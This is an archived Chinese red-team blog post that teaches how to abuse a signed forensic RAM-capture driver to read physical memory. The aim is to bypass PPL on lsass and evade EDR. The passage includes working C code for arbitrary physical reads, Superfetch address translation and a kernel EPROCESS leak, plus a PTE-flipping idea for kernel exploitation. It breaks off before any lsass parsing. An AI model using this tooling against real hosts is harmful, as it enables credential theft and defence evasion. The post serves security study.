---
title: 滥用合法驱动的艺术
author: Theme PaperMod
blog_name: EndlessParadox
blog_url: https://blog.endlessparadox.com/
source_url: https://blog.endlessparadox.com/posts/202607/%E6%BB%A5%E7%94%A8%E5%90%88%E6%B3%95%E9%A9%B1%E5%8A%A8%E7%9A%84%E8%89%BA%E6%9C%AF
published_at: '2026-07-06'
archived_at: '2027-01-01'
category: 13-network-system
tags: []
summary: 本文首发于先知社区 https://xz.aliyun.com/news/92398 在红队行动的过程中越来越多的Windows机器开启了PPL并且安装了EDR，在用户态下直接对lsass进程的内存读取几乎变的不可能，我看完了世界上所有关于dump
  lsass的相关的技术，可以确定之前的技术在现代防御全开的机器下基本上...
license: 版权归原作者所有
content_hash: sha256:084e32da16fff73bbe6f6620d10637c776005740291ddad59ba64864392b9fd3
---

> **原文标题**：滥用合法驱动的艺术
> **作者 / 博客**：Theme PaperMod（[EndlessParadox](https://blog.endlessparadox.com/)）
> **原文链接**：<https://blog.endlessparadox.com/posts/202607/%E6%BB%A5%E7%94%A8%E5%90%88%E6%B3%95%E9%A9%B1%E5%8A%A8%E7%9A%84%E8%89%BA%E6%9C%AF>
> **发布日期**：2026-07-06 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

本文首发于先知社区 <https://xz.aliyun.com/news/92398>

在红队行动的过程中越来越多的Windows机器开启了PPL并且安装了EDR，在用户态下直接对lsass进程的内存读取几乎变的不可能，我看完了世界上所有关于dump lsass的相关的技术，可以确定之前的技术在现代防御全开的机器下基本上都已经全部失效，本文将通过滥用合法驱动直接读取lsass的物理内存轻松绕过了PPL，顺便吊打所有EDR，完整的代码已经上传[Github](https://github.com/kaliworld/BypassPPL)，为保证大部分读者阅读体验，快速补充相关的windows机制基础知识。

### PPL的机制

PPL的全程是Protected Process Light（Windows进程保护等级)，微软最初为了版权的控制设计的机制，现在拿来保护lsass进程不被用户态下的任意进程读取内存，即使你具备最高的管理员或者System权限依然无法读取被PPL保护起来的内存。

![1.png](./images/01.webp)

PPL的本质是进程在内核空间维护的数据，这个数据叫做_EPROCESS，里面有一个Protection，不同内部结构在_EPROCESS偏移不同，完整结构见[文档](https://www.vergiliusproject.com/kernels/x64/windows-11/25h2/_EPROCESS)，这个标志位是在进程创建开始的时候指定的，并且需要系统特定的签名证书才能成功设置

```c
struct _EPROCESS
{
    struct _KPROCESS Pcb;                                                   //0x0
    struct _EX_PUSH_LOCK ProcessLock;                                       //0x1c8
    VOID* UniqueProcessId;                                                  //0x1d0
    struct _LIST_ENTRY ActiveProcessLinks;                                  //0x1d8
    struct _EX_RUNDOWN_REF RundownProtect;                                  //0x1e8
    ......
    struct _PS_PROTECTION Protection;                                       //0x5fa

    //这个Protection就是我们控制的
```

这个数据的类型为_PS_PROTECTION，名字叫Level，Level保存着三个变量

```c
//0x1 bytes (sizeof)
struct _PS_PROTECTION
{
    union
    {
        UCHAR Level;                                                        //0x0
        struct
        {
            UCHAR Type:3;                                                   //0x0
            UCHAR Audit:1;                                                  //0x0
            UCHAR Signer:4;                                                 //0x0
        };
    };
};
```

分别是Signer、Audit、Type，一个bytes里面有8bit，如下放置

```
bit7 bit6 bit5 bit4 bit3 bit2 bit1 bit0
Signer(4 bits) | Audit(1 bit) | Type(3 bits)
```

不同的PPL进程也有自己的访问控制，在同一Type下比较时，Signe数值通常越大，代表信任/保护等级越高，观察到windows defender的组件是的保护等级是Light (Antimalware)，系统核心进程的保护等级是Light (Windows)或者Light （winTcb)

![75.png](./images/02.webp)

从高到低，意味着系统进程可以访问windows defender的进程，而windows defender在Light (Antimalware)等级，意味着即使defender被漏洞等其他原因exploit了也无法访问比自己更高的保护等级

![59.png](./images/03.webp)

常规的安全软件的核心PPL进程被C:\Windows\System32\services.exe托管，着意味着第三方的组件的父进程都将被services拉起，这是合理的，因为即使是带签名的杀毒本身也无法直接拉起PPL进程，services在系统启动的那一刻就已经运行，具备受信任的能力被所有的杀毒/EDR组件托管，EDR安装时候向服务发起请求，托管到服务中，系统服务代劳核心PPL保护进程的启动

![67.png](./images/04.webp)

请注意，PPL只是保护等级，windows ACL依然生效，意味着如果一个进程PPL等级是普通用户进程，它在访问system进程的时候依然需要通过windows权限校验，结果显而易见是失败的。

### Windows的虚拟内存和物理内存

现代64位的windows系统，每个进程都拥有自己独立的虚拟内存空间，所以不同进程之间写入同一个虚拟地址不会互相干扰。

![25.png](./images/05.webp)

windows为了节省实际内存占用空间，会把使用频繁的dll放到一个相同的虚拟地址内部，对于类似ntdll.dll和其中的函数地址是完全一样的，如果进程A尝试写入这个ntdll.dll，会触发写时复制机制，系统立刻开辟新的空间不至于干扰到其他进程的的空间：

![32.png](./images/06.webp)

windows用户态下的进程实际都只使用48位地址其余高位均为0，虚拟地址实际上并非毫无意义的随机的值，虚拟地址是重要的索引，被windows内存管理器使用，用这个值来翻译到实际存放的物理地址空间拿到正确的值，具体翻译过程如下：

![24.png](./images/07.webp)

第一步，拿到前面9位的值作为索引，上面的图片是值是1，拿到rc3寄存器的值作为一级页表的索引，这个地址就是PML4[1]
第二步，取出PML4[1]的实际值，作为下一级页表的起始和第二个9位索引拿到真实的值，也就是PDPT[309]
第三步、第四步类似上面的逻辑遍历四级页表，找到物理页的起始的值，加上最后的12位偏移就代表着实际的物理地址空间。

上面说的非常抽象，为了读者便于理解我下面编写一个简单的演示代码，演示虚拟内存和物理内存的关系：

```c
// demo.cpp : This file contains the 'main' function. Program execution begins and ends there.
//

#include <iostream>

int main()
{

    char string[] = "endlessparadox";

    printf("the virutal address is %p\n", string);
    getchar();

}
```

编译后运行，你将看清晰的看到虚内存中对应的字符endlessparadox，左上角虚拟地址是0000002080CFFDF0，右下角的内存空间

![76.png](./images/08.webp)

为了直接访问物理地址，我们需要找到进程中的cr3的值，这个值默认放在内核空间的dirbase中，每个进程的cr3都是不一样的：

```
!process 0 0 demo.exe
```

![34.png](./images/09.webp)

切换内核调试的当前进程demo.exe，后续翻译地址走当前进程：

```
.process /r /p ffff908ad70be080
```

为了避免类似刚刚繁琐的计算可以直接用!vtop命令完成虚拟地址转换物理地址

```
!vtop 0 0000002080CFFDF0
```

windbg下自动遍历节点，最后一行便是物理内存的地址1f7cafdf0：

![38.png](./images/10.webp)

在windbg物理内存的地址使用下面的命令，我们清晰的看到实际物理内存的值和虚拟内存的值是也是我的id，非常精准的：

```
!db 1f7cafdf0
```

![35.png](./images/11.webp)

为了读者理解PTE重要性，我要分享一个冷门的知识，在所有windows的系统中，有一个不被内核随机化alsr影响的地方叫做KUSER_SHARED_DATA，[这个地址](https://www.microsoft.com/en-us/msrc/blog/2022/04/randomizing-the-kuser_shared_data-structure-on-windows)windows全版本内核地址固定为0xFFFFF780-00000000，我们可以!pte展开这个数据结构

```c
0: kd> !pte 0xFFFFF780`00000000
                                           VA fffff78000000000
PXE at FFFFA753A9D4EF78    PPE at FFFFA753A9DEF000    PDE at FFFFA753BDE00000    PTE at FFFFA77BC0000000
contains 0000000003700063  contains 0000000003701063  contains 0000000003702063  contains 8000000003725963
pfn 3700      ---DA--KWEV  pfn 3701      ---DA--KWEV  pfn 3702      ---DA--KWEV  pfn 3725      -G-DA--KW-V
```

![50.png](./images/12.webp)

认真观察windbg的输出，每个page table级的下面都有自己的pfn，对于上面的图片转到下一级翻译，结合之前的解释，对应图如下：

![60.png](./images/13.webp)

读者可能会问，里面的字符有什么含义？这实际上是页的属性。

D代表`Dirty` 代表当前页已经被写入
A代表Accessed,表示该页已经被访问过
K代表Kernel，表示该页是否属于内核空间
E代表execution，表示页可以执行
V代表Valid，表示当前当前页是否在内存中（windows有内存换页机制，会不定期把内存的的数据换到磁盘上节约实际物理内存空间）
G代表Global，全局作用，代表当前页属于全局共享的页（一般内核态为全局共享）

最终的翻译出来实际的地址-G-DA–KW-V代表着内核可写入的有效地址，具体flag位置如下图所示

![61.png](./images/14.webp)

虽然和我们本文驱动没有太大关系，但实际对windows的内核漏洞利用有着深刻影响，意味着如果有一个任意地址写原语，我们可以直接定位到PTE的flag虚拟地址，控制这个位置并且修改为可以执行，不需要构造ROP去调API来修改内存权限，直接修改的PTE权限，这样在内核空间的RWX内存就开辟出来了，而且还是不被地址随机化影响的KUSER_SHARED_DATA

读者有兴趣可以认真看一下flag，都可以在windbg的手册里面找到更具体的说明：

![33.png](./images/15.webp)

综合来看，显而易见的，如果我们能够直接读取物理内存并且解析还原虚拟内存出来，100%可以直接绕过PPL，然而用户态下肯定是无法直接读取物理内存的，我们得找一个能帮我们的驱动完成这件事情。

### 驱动基础知识的速成

> **Windows驱动本质上是在内核态运行、受I/O管理器统一调度，通过IRP处理设备请求与操作系统协同工作的系统模块。**

读者想必非常熟悉用户态和内核态的概念，~~如果不熟悉压根看不到这个地方，前面就已经懵逼了~~，接下里只需要理解I/O管理器和IRP是什么基本上就可以理解驱动工作的原理了。

#### I/O 系统和 I/O 管理器

I/O 系统的整体架构如下，系统上不同的应用、服务都要通过I/O系统并正确的把请求传递给驱动才能工作，我们用户态下的系统是不可能直接越过I/O系统直接和驱动沟通，不同的请求将交给I/O系统的部分组件工作：

- 对于wmi服务交给wmi routines处理
- 电源相关的交给PnP电源管理器处理
- 常规的NT api xxx将交给I/O管理器处理

![65.png](./images/16.webp)

为了更好的展示理解，我随机找一个系统驱动下断点，然后展示整个调用栈：

![48.png](./images/17.webp)

- 00 是afd!AfdDispatchDeviceControl，是驱动内部实现的函数
- 01 到03，这些都是io管理器相关的函数，就是IopXxxControlFile、IopSynchronousServiceTail、IofCallDriver完成了I/O管理器最主要的工作
- 04是NtDeviceIoControlFile函数，就是NtDeviceIoControlFile对应的内核函数
- 05是系统SSDT表，syscall发起后第一个地方就的跳到这里
- 06-09都是用户态下的了，大家已经很熟悉了

#### 驱动和用户态的沟通模式

驱动可以创建SymbolicLink，将驱动当前关联的设备对象映射出去给用户态下访问，内核api如下：

```c
NTSTATUS IoCreateSymbolicLink(
  [in] PUNICODE_STRING SymbolicLinkName,
  [in] PUNICODE_STRING DeviceName
);
```

使用方法如下，可以看到将设备和linkname关联起来了：

```c
UNICODE_STRING string_device;
RtlInitUnicodeString(&string_device, L"\\Device\\endlessparadox");
IoCreateSymbolicLink(&linkname, &string_device);
```

winobj观察系统，大量设备都通过这种方法暴露出来给外部访问

![69.png](./images/18.webp)

要打开访问对应的驱动就用CreateFileA，CreateFile不仅可以打开文件，也可以打开驱动设备

```c
HANDLE CreateFileA(
  [in]           LPCSTR                lpFileName,
  [in]           DWORD                 dwDesiredAccess,
  [in]           DWORD                 dwShareMode,
  [in, optional] LPSECURITY_ATTRIBUTES lpSecurityAttributes,
  [in]           DWORD                 dwCreationDisposition,
  [in]           DWORD                 dwFlagsAndAttributes,
  [in, optional] HANDLE                hTemplateFile
);
```

使用例子，直接把Device换成.\即可：

```c
HANDLE dvice = CreateFile(L"\\\\.\\endlessparadox", GENERIC_READ | GENERIC_WRITE, 0,NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
```

打开设备后，操作驱动就如同操作文件一般简单，IO管理器会将请求封装成IRP请求，虽然api都是readfile和wirtefile，实际上和文件没有任何关系，我们触发是的IO管理器的封装，实际上只是把数据传递给了驱动对应的函数，并且让驱动自己决定做对应的操作（任意代码的操作，和文件没有半毛钱关系）

![14.png](./images/19.webp)

驱动一旦接收到IRP，就会进入驱动自己的IRP处理函数，函数具体可能依赖更底层的硬件将转发到更底层的HAL进行处理；也可能当前模式下的内核API已经能搞定，就不向下转发自己处理；有可能当前的操作依赖其他驱动，则将IRP传递到其他驱动让其他驱动模块处理；不论如何是否成功或者失败，都需要返回IRP（否则线程将一直等待这个IRP，而且无法从内核返回，进程和线程都会卡死），解读图如下：

![18.png](./images/20.webp)

#### I/O request packets (IRP)

刚刚我们一直在说IRP，I/O request packets，到底是什么呢？简单理解，就是一个被I/O管理器创建的数据包即可，没有什么魔法（数据包被传来传去增加了复杂度而已），数据包有不同的类型，专业术语叫做major function codes，具体来说是IRP_MJ_XXX，这些不同的IRP交给驱动内部不同的函数处理，这样驱动不至于复杂度爆炸：

- IRP_MJ_SET_INFORMATION
- [**IRP_MJ_READ**](https://learn.microsoft.com/en-us/windows-hardware/drivers/kernel/irp-mj-read)
- [**IRP_MJ_WRITE**](https://learn.microsoft.com/en-us/windows-hardware/drivers/kernel/irp-mj-write)
- [**IRP_MJ_INTERNAL_DEVICE_CONTROL**](https://learn.microsoft.com/en-us/windows-hardware/drivers/kernel/irp-mj-internal-device-control)
- 等等等，就不啰嗦了

比起刚刚抽象的概念，我更在乎它可以做什么，如何传递进去数据，怎么样拿到返回的数据，观察[IRP](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ns-wdm-_irp) 的结构体，重要的几个数据如下：

- SystemBuffer 记录了用户态下传到驱动的数据（默认放到这个部分）
- RequestorMode 记录了这个IRP是用户模式还是内核模式
- UserBuffer 驱动返回给用户态的参数，并且只在[IRP_MJ_DEVICE_CONTROL](https://learn.microsoft.com/en-us/windows-hardware/drivers/ifs/irp-mj-device-control) 和[IRP_MJ_INTERNAL_DEVICE_CONTROL](https://learn.microsoft.com/en-us/windows-hardware/drivers/kernel/irp-mj-internal-device-control) 种类下的情况生效

![11.png](./images/21.webp)

![16.png](./images/22.webp)

实际上我们这些缓冲的输入输出数据IRP完全对应ReadFile WriteFile DeviceIoControl api，驱动就是从我们这个用户态API拿的数据，只不过经过了一层I/O管理器的包装而已

```c
BOOL ReadFile(
  [in]                HANDLE       hFile,
  [out]               LPVOID       lpBuffer, //这里！具体是irp_mj_read
  [in]                DWORD        nNumberOfBytesToRead,
  [out, optional]     LPDWORD      lpNumberOfBytesRead,
  [in, out, optional] LPOVERLAPPED lpOverlapped
);
```

```c
BOOL WriteFile(
  [in]                HANDLE       hFile,
  [in]                LPCVOID      lpBuffer,  //这里！具体是irp_mj_write
  [in]                DWORD        nNumberOfBytesToWrite,
  [out, optional]     LPDWORD      lpNumberOfBytesWritten,
  [in, out, optional] LPOVERLAPPED lpOverlapped
);
```

```c
BOOL DeviceIoControl(
  [in]                HANDLE       hDevice,
  [in]                DWORD        dwIoControlCode,
  [in, optional]      LPVOID       lpInBuffer,   //这里是输入,具体是IRP_MJ_DEVICE_CONTROL

  [in]                DWORD        nInBufferSize,
  [out, optional]     LPVOID       lpOutBuffer,  //这里是输出，具体是IRP_MJ_DEVICE_CONTROL
  [in]                DWORD        nOutBufferSize,
  [out, optional]     LPDWORD      lpBytesReturned,
  [in, out, optional] LPOVERLAPPED lpOverlapped
);
```

接下来可以正式找个目标了，很快一番搜索，我找来了一个内存取证的驱动，具有潜在的武器化可能性，不过具体还是要逆向才能知道。

### 驱动逆向

正式开始进行驱动逆向，先找到驱动入口函数_start/diver_entry：

![8.png](./images/23.webp)

跟进这个函数sub_140006000：

![7.png](./images/24.webp)

认真观察对比反编译的代码，IoCreateDevice创建了一个驱动设备叫做\Device\MagnetRAMCapture
它通过IoCreateSymbolicLink符号暴露出来，得以在用户态下可以访问，这个符号链接就是\DosDevices\MagnetRAMCapture，中间的都是派遣函数majorfunction[xxx]对应的处理函数，如下可以拉个驱动的头文件看一下：

sub_140005090对应IRP_MJ_CREATE和IRP_MJ_CLOSE
sub_1400050d0对应IRP_MJ_DEVICE_CONTROL
sub_140005150对应IRP_MJ_READ

![57.png](./images/25.webp)

逆向sub_140005090,发现这个只是控制irp的和data_140003010的函数，不是我们要的物理读取功能

```c
140005090    int64_t sub_140005090(int64_t arg1, IRP* arg2)

14000509c        if ((arg2->Flags).b s>= 0)
1400050a7            data_140003010 -= 1
14000509c        else
14000509e            data_140003010 += 1
14000509e
1400050ae        arg2->IoStatus..Status = 0
1400050b5        arg2->IoStatus.Information = 0
1400050bc        IofCompleteRequest(Irp: arg2, PriorityBoost: 0)
1400050c8        return 0
```

逆向sub_1400050d0，发现这个IOCTL需要0x222000这个固定的值，data_140003020这个是全局变量的flag，值为0，光看这个只能知道对这个进行了操作并且把值返回给了用户态

```c
1400050d0    uint64_t sub_1400050d0(int64_t arg1, IRP* arg2)

1400050df        void* Overlay = arg2->Tail.Overlay.__offset(0x40).q
1400050f0        int32_t rdi
1400050f0
1400050f0        if (*(Overlay + 0x18) == 0x222000)
1400050ff            int32_t rax_2 = data_140003020 << 4
1400050ff
140005105            if (*(Overlay + 8) u< rax_2)
140005124                rdi = -0x3fffffdd
140005105            else
140005117                sub_140001040(arg2->AssociatedIrp.MasterIrp, data_140003028, zx.q(rax_2))
14000511c                rdi = 0
14000511e                arg2->IoStatus.Information = zx.q(rax_2)
1400050f0        else
1400050f2            rdi = -0x3ffffff0
1400050f2
14000512b        arg2->IoStatus..Status = rdi
140005131        IofCompleteRequest(Irp: arg2, PriorityBoost: 0)
140005148        return zx.q(rdi)
```

继续逆向sub_140005150,sub_140005150又调用了sub_140005200

```c
140005150    uint64_t sub_140005150(int64_t arg1, IRP* arg2)

14000515f        void* Overlay = arg2->Tail.Overlay.__offset(0x40).q
14000516d        uint64_t rsi = zx.q(*(Overlay + 8))
140005176        int32_t rax =
140005176            sub_140005200(*(Overlay + 0x18), zx.q(rsi.d), arg2->AssociatedIrp.MasterIrp)
14000517b        int32_t rdi = rax
14000517b
14000517f        if (rax s>= 0)
140005181            rdi = 0
140005183            arg2->IoStatus.Information = rsi
140005183
140005189        arg2->IoStatus..Status = rdi
14000518f        IofCompleteRequest(Irp: arg2, PriorityBoost: 0)
1400051a6        return zx.q(rdi)
```

跟进sub_140005200，总算看到了我们想要的物理内存符号RtlInitUnicodeString(&DestinationString, SourceString: \Device\PhysicalMemory")，毫无疑问，IRP_MJ_READ就是触发拿到物理内存的分支了

![6.png](./images/26.webp)

这个函数里面又出现了data_140003020，并且如果传递进来的参数小于它强制跳转返回失败

```c
140005249        if (arg3 == 0 || (0xfff & arg1) != 0 || (0xfff & arg2) != 0
140005249                || arg1 s>= data_140003018)
```

data_140003020到底是什么东西？追一下，右下角交叉引用发现sub_140005000函数调用了它：

![9.png](./images/27.webp)

sub_140005000里面使用了MmGetPhysicalMemoryRanges，根据英文名猜测这个就是物理地址的范围，如果传递进去的物理地址超过了最大范围就强制返回STATUS_INVALID_PARAMETER确保安全

![10.png](./images/28.webp)

这两个参数需要低3位和0xffff = 0 ，意味着只有0能达到这个效果，我们传递这两个参数的时候必须要给低3位全给0才能满足进入条件

```
 || (0xfff & arg1) != 0 || (0xfff & arg2) !=
```

ZwOpenSection和ZwMapViewOfSection将对象\Device\PhysicalMemory映射出来，是最核心的函数

```c
NTSTATUS rax_3 = ZwMapViewOfSection(SectionHandle: var_60,
ProcessHandle: -ffffffffffffffff, &BaseAddress, ZeroBits: 0,
CommitSize: arg_10, &SectionOffset, ViewSize: &arg_10,
InheritDisposition: ViewUnmap, AllocationType: 0, Win32Protect: 2)
```

ZwMapViewOfSection有文档，直接看微软文档，有三个关键的参数需要我们理解：

![27.png](./images/29.webp)

- BaseAddress，固定是0，这个是地址的起始，在这个对象也就代表着物理地址的起始
- CommitSize，来源是arg_10意味着是从用户态下拿到的地址范围大小
- SectionOffset官方文档说是针对页偏移的地址，由于起始地址位0，偏移是针对物理地址0的偏移SectionOffset实际上完全等价于实际物理地址

大概能猜测出来，用户态需要提供两个参数，这两个参数一个是物理地址，另一个是要读取的大小，这个函数对应的IRP是IRP_MJ_READ，也就是用户态下的ReadFile，传递物理地址和偏移地址如下：

```c
BOOL ReadFile(
  [in]                HANDLE       hFile,
  [out]               LPVOID       lpBuffer,   //我们接受内核出来的数据，从这个buff出来
  [in]                DWORD        nNumberOfBytesToRead, // 要读取的大小
  [out, optional]     LPDWORD      lpNumberOfBytesRead, // NULL
  [in, out, optional] LPOVERLAPPED lpOverlapped  // 从这里给物理地址
);
```

回到最开始的时候，驱动已经设置了一个DeviceObject_1->Flags |= DO_BUFFERED_IO的flag，DO_BUFFERED_IO代表着由io管理器来搬运数据，就不需要考虑内核到用户数据搬运的问题了，直接打开设备即可，这样就拿到了设备的HANDLE

```c
HANDLE hDevice = CreateFileA("\\\\.\\MagnetRAMCapture",
        GENERIC_READ,
        0,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
);
```

我编写了任意读取函数如下，接受上面的hDevice，任意物理地址、要读取的物理内存大小、驱动返回的实际内容：

```c
BOOL ReadPhysicalMemory(HANDLE hDevice, LARGE_INTEGER physicalAddress, DWORD sizeToRead, std::vector<BYTE>& outBuffer) {
 //进行修正，驱动有合法校验必须0x000地址为0
    DWORD pageOffset = physicalAddress.QuadPart % PAGE_SIZE;
    LARGE_INTEGER alignedAddress;
    alignedAddress.QuadPart = physicalAddress.QuadPart - pageOffset;
    DWORD totalRequiredLength = pageOffset + sizeToRead;
    DWORD alignedSize = ((totalRequiredLength + PAGE_SIZE - 1) / PAGE_SIZE) * PAGE_SIZE;
    //分配适合的内存大小
    BYTE* tempBuffer = (BYTE*)VirtualAlloc(NULL, alignedSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    OVERLAPPED ol = { 0 };
    ol.Offset = alignedAddress.LowPart;
    ol.OffsetHigh = alignedAddress.HighPart;

    DWORD bytesRead = 0;
    // bytesRead是我们要读取的大小，驱动侧从这个地方接受
    // ol这个结构里面接受物理地址，修正的地址
    BOOL success = ReadFile(hDevice, tempBuffer, alignedSize, &bytesRead, &ol);
	 //ReadFile拿回内核空间地址后
    if (success && bytesRead >= totalRequiredLength) {
        outBuffer.resize(sizeToRead);
        std::memcpy(outBuffer.data(), tempBuffer + pageOffset, sizeToRead);
    }
    else {
        success = FALSE;
    }

    return success;
}
```

验证一下发现，对比内核调试器的效果没有任何问题，内部的值都是完全一致的：

![74.png](./images/30.webp)

![45.png](./images/31.webp)

当我开始着手开发解析lsass物理内存的时候，我突然发现了一个大问题，我没办法拿到直接用这个驱动拿到内核空间的CR3的值！这只是个任意物理读，我需要用这个物理内存读去读内核空间里面的CR3才能算出实际物理地址，但是要定位这个CR3的值需要我使用这个任意物理读，这就死循环了啊，难道还要再带一个有CR3寄存器读取的驱动漏洞吗？

### superfetch 来救急

还不是放弃的时候，经过了几天的研究查阅大量资料，blackhat的一个演讲提到了一个windows服务sysmain，这个发现隶属这个服务有一种神奇的机制叫做superfetch，这个sysmain默认全版本windows都有,并且是默认运行的

![26.png](./images/32.webp)

![73.png](./images/33.webp)

superfetch本来为了加速系统运行（虚拟到物理地址进行四级转换太慢了），提前记录好了虚拟地址到物理地址的转换，有sedebug权限可以直接通过NtQuerySystemInformation将这个映射返回

```c
NtQuerySystemInformation(SystemSuperfetchInformation,&superfetch_info, sizeof(superfetch_info), return_length);
```

为了快速推进，我决定参考 <https://github.com/jonomango/superfetch>
使用这个库非常简单，只需要几行代码：

```c
int main()
{
    void const* const kernel_base = reinterpret_cast<void const*>(0xfffff8061e011000);
    auto const mm = spf::memory_map::current();

    void const* const virt = kernel_base;
    std::uint64_t const phys = mm->translate(virt);

    std::printf("the vir address is %p -> the phys is %zX\n", virt, phys);
    return 0;
}
```

这样就可以直接跳过CR3的限制问题，再次测试完美运行！

![68.png](./images/34.png)

![42.png](./images/35.webp)

读者可能觉得岂不是前面学转换就浪费了？很遗憾的是这个机制只能直接拿内核态的地址，由于内核态的空间是对全进程一致的。像前面学就基础知识，每个进程的64位虚拟地址空间是独立的，我们没办法直接传递lsass内存虚拟内存过去，不过已经足够了，看看我们要的这个lsass进程dirbase的地址在哪里？

```
!process 0 0 lsass.exe
```

将lsass内核中维护的进程地址_KPROCESS传递过去，偏移+0x028就是我们要的CR3的值

```
dt _KPROCESS ffffc607347e7080
```

![49.png](./images/36.webp)

ffffc607347e7080就在内核空间，看到了高位全是FFFF吗，我们就在刚刚已经学过了用户态高位都是0，系统范围的地址虽然是随机分配的，但是其实是在一个固定`0xFFFF000000000000 - 0xFFFFFFFFFFFFFFFF`.范围内随机，具体随机的类型见下图：

![12.png](./images/37.webp)

EPROCESS和KPROCESS其实地址是完全一样的，我们要的_KPROCESS就在内核空间，我们已经解决了两个问题，物理地址读取靠驱动，superfetch把内核虚拟地址转换成物理地址，现在问题是我们如何知道lsass的_KPROCESS虚拟地址在哪里？

### 泄漏 EPROCESS/KPROCESS 地址

在windows编程中到处充斥着HANDLE类型，也就是句柄，读者一定非常熟悉了，HANDLE在用户态来看是一个毫无意义的数值，使用这个HANDLE编程的时候我们只是把这个数值传来传去，对于内核来说HANDLE实际上是一个对应具体对象的指针索引，这个指针有着明确的虚拟地址地址，如何能把这个指针实际从内核捞出来呢？

又是我们的好伙伴NtQuerySystemInformation！请求SystemHandleInformation会返回_SYSTEM_HANDLE_INFORMATION结构体

```c
NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)SystemHandleInformation, info, len, &out);
```

这个结构体里面又有SYSTEM_HANDLE_TABLE_ENTRY_INFO，具体是上面呢？

```c
typedef struct _SYSTEM_HANDLE_INFORMATION {
    ULONG NumberOfHandles;
    SYSTEM_HANDLE_TABLE_ENTRY_INFO Handles[1];
} SYSTEM_HANDLE_INFORMATION, * PSYSTEM_HANDLE_INFORMATION;
```

就是如下，实际虚拟地址就是Object：

```c
typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO {
    USHORT UniqueProcessId;
    USHORT CreatorBackTraceIndex;
    UCHAR  ObjectTypeIndex;
    UCHAR  HandleAttributes;
    USHORT HandleValue;
    PVOID  Object; // this is we want !
    ULONG  GrantedAccess;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO, * PSYSTEM_HANDLE_TABLE_ENTRY_INFO;
```

总体扫描代码就如下了：

```c
ULONG64 LeakSystemEprocess() {
    printf("[+] Leaking System EPROCESS\n"); fflush(stdout);

    // 我们直接打开留下这个system的句柄
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, 4);
    if (!hProcess) {
        printf("[-] OpenProcess(PID 4) failed: %lu\n", GetLastError());
        return 0;
    }

    DWORD myPid = GetCurrentProcessId();
    USHORT myHandleValue = (USHORT)(ULONG_PTR)hProcess;

    printf("[+] Opened handle to SYSTEM process (PID 4)\n");
    printf(">    Current PID:  %lu\n", myPid);
    printf(">    Handle value: 0x%x\n", myHandleValue);
    fflush(stdout);

    // Handle Table
    printf("[+] Querying SystemHandleInformation table of current process\n");
    fflush(stdout);

    ULONG len = sizeof(SYSTEM_HANDLE_INFORMATION);
    PSYSTEM_HANDLE_INFORMATION info = NULL;
    NTSTATUS status;
    ULONG out;
    ULONG iterations = 0;

    do {
        len *= 2;
        if (info) GlobalFree(info);
        info = (PSYSTEM_HANDLE_INFORMATION)GlobalAlloc(GMEM_ZEROINIT, len);
        if (!info) {
            printf("[-] GlobalAlloc failed at len=%lu\n", len);
            CloseHandle(hProcess);
            return 0;
        }
        status = NtQuerySystemInformation(
            (SYSTEM_INFORMATION_CLASS)SystemHandleInformation, info, len, &out);
        iterations++;
    } while (status == (NTSTATUS)0xC0000004);

    if (status != 0) {
        printf("[-] NtQuerySystemInformation failed: 0x%08X (after %lu resizes)\n", status, iterations);
        CloseHandle(hProcess);
        GlobalFree(info);
        return 0;
    }

    printf("[+] Handle table queried successfully\n");
    printf(">    Buffer size:    %lu bytes\n", len);
    printf(">    Resize rounds:  %lu\n", iterations);
    printf(">    Total handles:  %lu\n", info->NumberOfHandles);
    printf("[+] Searching for handle 0x%x in handle table\n", myHandleValue);
    fflush(stdout);

    ULONG64 systemEprocess = 0;
    ULONG scanned = 0;
    ULONG matchesPid = 0;

    for (ULONG i = 0; i < info->NumberOfHandles; i++) {
        SYSTEM_HANDLE_TABLE_ENTRY_INFO entry = info->Handles[i];
        scanned++;

        if (entry.UniqueProcessId == myPid) {
            matchesPid++;

            if (entry.HandleValue == myHandleValue) {
                systemEprocess = (ULONG64)entry.Object;
                printf("[+] Match found at index %lu / %lu\n", i, info->NumberOfHandles);
                printf(">    PID:                      %u\n", entry.UniqueProcessId);
                printf(">    Handle:                   0x%x\n", entry.HandleValue);
                printf(">    Object (System EPROCESS): 0x%llx\n", systemEprocess);
                //printf(">    ObjectType:               0x%x\n", entry.ObjectTypeIndex);
                //printf(">    Access:                   0x%lx\n", entry.GrantedAccess);
                fflush(stdout);
                break;
            }
        }
    }

    if (!systemEprocess) {
        printf("[-] Handle not found. Scanned %lu entries, %lu matched our PID\n", scanned, matchesPid);
    }

    CloseHandle(hProcess);
    GlobalFree(info);

    return systemEprocess;
}
```

编译运行一下：

![71.png](./images/38.webp)

windbg验证一下，PROCESS也是ffff908ad0685040：

![47.png](./images/39.webp)

现在只是知道了system 进程的EPROCESS，如何才能知道lsass进程的EPROCESS？我有幸学习过rootkit中有一种叫做断链的进程隐藏技术，知道了所有的进程都是通过双向链表挂在一起的，并且首尾相连，沿着system的EPROCESS就一定能找到lsass的EPROCESS

让我们先理解一下双向链表结构体，再演示windbg如何走：

`LIST_ENTRY` 结构体如下：

```c
typedef struct _LIST_ENTRY {
  struct _LIST_ENTRY *Flink;
  struct _LIST_ENTRY *Blink;
} LIST_ENTRY, *PLIST_ENTRY, PRLIST_ENTRY;
```

Flink是一个_LIST_ENTRY指针，指向_LIST_ENTRY列表中的下一个条目
Blink也是一个_LIST_ENTRY指针，指向_LIST_ENTRY列表中的上一个条目

中间悬空的节点如下

![19.png](./images/40.webp)

记住，LIST_ENTRY本身只是一个数据类型，一般嵌入在更大的数据类型里面，EPROCESS中的ActiveProcessLinks就是LIST_ENTRY类型，走ActiveProcessLinks就能将整个进程串起来。

我们先展开ffff908ad0685040，拿到ActiveProcessLinks

```c
dt nt!_EPROCESS  ffff908ad0685040 -y ImageFileNam UniqueProcessId ActiveProcessLinks
```

